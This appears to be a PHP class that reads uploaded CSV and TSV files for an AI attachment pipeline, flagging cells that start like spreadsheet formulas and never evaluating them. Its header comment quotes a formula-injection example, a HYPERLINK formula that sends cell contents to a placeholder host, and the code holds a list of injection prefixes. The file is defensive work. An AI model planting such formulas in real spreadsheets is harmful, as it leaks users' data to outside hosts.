<?php

declare(strict_types=1);

namespace App\Domain\Ai\Attachments\Readers;

use App\Domain\Ai\Attachments\Extraction;
use App\Domain\Ai\Attachments\Kinds;
use App\Domain\Ai\Attachments\Limits;
use App\Domain\Ai\Attachments\Reader;
use App\Models\AiAttachment;

/**
 * CSV and TSV: rows of cells, read as cells and never as anything else.
 *
 * The thing this reader is careful about is the oldest trick in spreadsheet files. A cell
 * beginning `=`, `+`, `-`, `@`, or a tab or carriage return, is a formula to Excel and a string
 * to everything else. Premier's own exports already guard the outbound direction — *"prevent
 * spreadsheet formula injection"* — and this is the inbound one: a cell like
 * `=HYPERLINK("http://x/?"&A1,"click")` is read as the eleven characters it is, recorded as a
 * cell that *looked* like a formula, and never evaluated by anything. Nothing here can
 * evaluate it: there is no formula engine in this path, by design rather than by omission.
 *
 * The delimiter is sniffed from the header line rather than taken from the extension, because
 * a `.csv` exported by a machine set to a European locale is semicolon-separated and reading
 * it as commas gives one very wide column and no usable rows.
 */
final class DelimitedReader implements Reader
{
    /** What a cell starts with to be a formula in a spreadsheet application. */
    private const FORMULA_STARTS = ['=', '+', '-', '@', "\t", "\r"];

    public function kind(): string
    {
        return Kinds::DELIMITED;
    }

    public function version(): string
    {
        // 2: says so where the rows that were read are longer than what is kept of a file.
        return '2';
    }

    public function read(string $path, string $extension): Extraction
    {
        $raw = file_get_contents($path, false, null, 0, Limits::bytes());

        if ($raw === false) {
            return Extraction::unread(AiAttachment::FAILED, 'unreadable');
        }

        $text = Text::clean($raw);

        if ($text === null) {
            return Extraction::unread(AiAttachment::UNREADABLE_TEXT, 'not_text');
        }

        if (trim($text) === '') {
            return Extraction::unread(AiAttachment::EMPTY, 'no_content');
        }

        $delimiter = $this->delimiter($text, $extension);
        [$rows, $widest, $formulas, $truncated] = $this->rows($text, $delimiter);

        if ($rows === []) {
            return Extraction::unread(AiAttachment::EMPTY, 'no_content');
        }

        $header = $rows[0];
        [$kept, $cut] = $this->render($rows);
        $summary = [
            'format' => $extension,
            'delimiter' => $delimiter === "\t" ? 'tab' : $delimiter,
            'columns' => array_values(array_map(static fn (string $c): string => mb_strimwidth($c, 0, 60, '…'), $header)),
            'data_rows' => count($rows) - 1,
            // Said out loud, because a reader looking at an answer drawn from this file should
            // know that some of these cells were formulas in the original and that what was
            // read is their text, not their result.
            'formula_cells' => $formulas,
        ];

        return Extraction::read(
            text: $kept,
            summary: $summary,
            rows: count($rows),
            columns: $widest,
            truncated: $truncated || $cut,
        );
    }

    /**
     * Which character separates the cells.
     *
     * Counted on the first non-empty line only: the header is the line most likely to be
     * free of delimiters inside quoted values, so it gives the cleanest count.
     */
    private function delimiter(string $text, string $extension): string
    {
        if (mb_strtolower($extension) === 'tsv') {
            return "\t";
        }

        $first = strtok($text, "\n");

        if ($first === false) {
            return ',';
        }

        $counts = [];

        foreach ([',', ';', "\t", '|'] as $candidate) {
            $counts[$candidate] = substr_count($first, $candidate);
        }

        arsort($counts);
        $best = array_key_first($counts);

        return $counts[$best] > 0 ? (string) $best : ',';
    }

    /**
     * Parse the rows.
     *
     * `str_getcsv` rather than a hand-rolled split, because quoting and escaped quotes are
     * exactly where a hand-rolled one goes wrong, and a misparsed row is a wrong figure.
     *
     * @return array{0: list<list<string>>, 1: int, 2: int, 3: bool}
     */
    private function rows(string $text, string $delimiter): array
    {
        $out = [];
        $widest = 0;
        $formulas = 0;
        $truncated = false;
        $limit = Limits::rows();
        $columns = Limits::columns();

        foreach (explode("\n", $text) as $line) {
            if (trim($line) === '') {
                continue;
            }

            if (count($out) >= $limit) {
                $truncated = true;

                break;
            }

            $cells = str_getcsv($line, $delimiter, '"', '\\');
            $widest = max($widest, count($cells));

            if (count($cells) > $columns) {
                $cells = array_slice($cells, 0, $columns);
                $truncated = true;
            }

            $row = [];

            foreach ($cells as $cell) {
                $value = trim((string) $cell);

                foreach (self::FORMULA_STARTS as $start) {
                    if ($value !== '' && str_starts_with($value, $start) && $value !== '-') {
                        // Counted, not changed. The reader asked for the contents of their
                        // file and this is the contents; what matters is that it stays a
                        // string on every path out of here.
                        $formulas++;

                        break;
                    }
                }

                $row[] = $value;
            }

            $out[] = $row;
        }

        return [$out, $widest, $formulas, $truncated];
    }

    /**
     * Render the rows back as a pipe table.
     *
     * Not the original CSV: a model reads `A | B | C` more reliably than it reads quoting
     * rules, and re-rendering means every cell that reaches it has already been through the
     * parser rather than being handed the raw line to re-split itself.
     *
     * @param  list<list<string>>  $rows
     * @return array{0: string, 1: bool} the table, and whether any of it was left out
     */
    private function render(array $rows): array
    {
        $lines = [];
        $short = false;

        foreach ($rows as $row) {
            $lines[] = implode(' | ', array_map(
                static function (string $cell) use (&$short): string {
                    $short = $short || mb_strwidth($cell) > Text::OF_A_CELL;

                    return mb_strimwidth(str_replace(['|', "\n"], [' ', ' '], $cell), 0, Text::OF_A_CELL, '…');
                },
                $row,
            ));
        }

        [$text, $cut] = Text::cap(implode("\n", $lines), Limits::storedCharacters());

        return [$text, $cut || $short];
    }
}
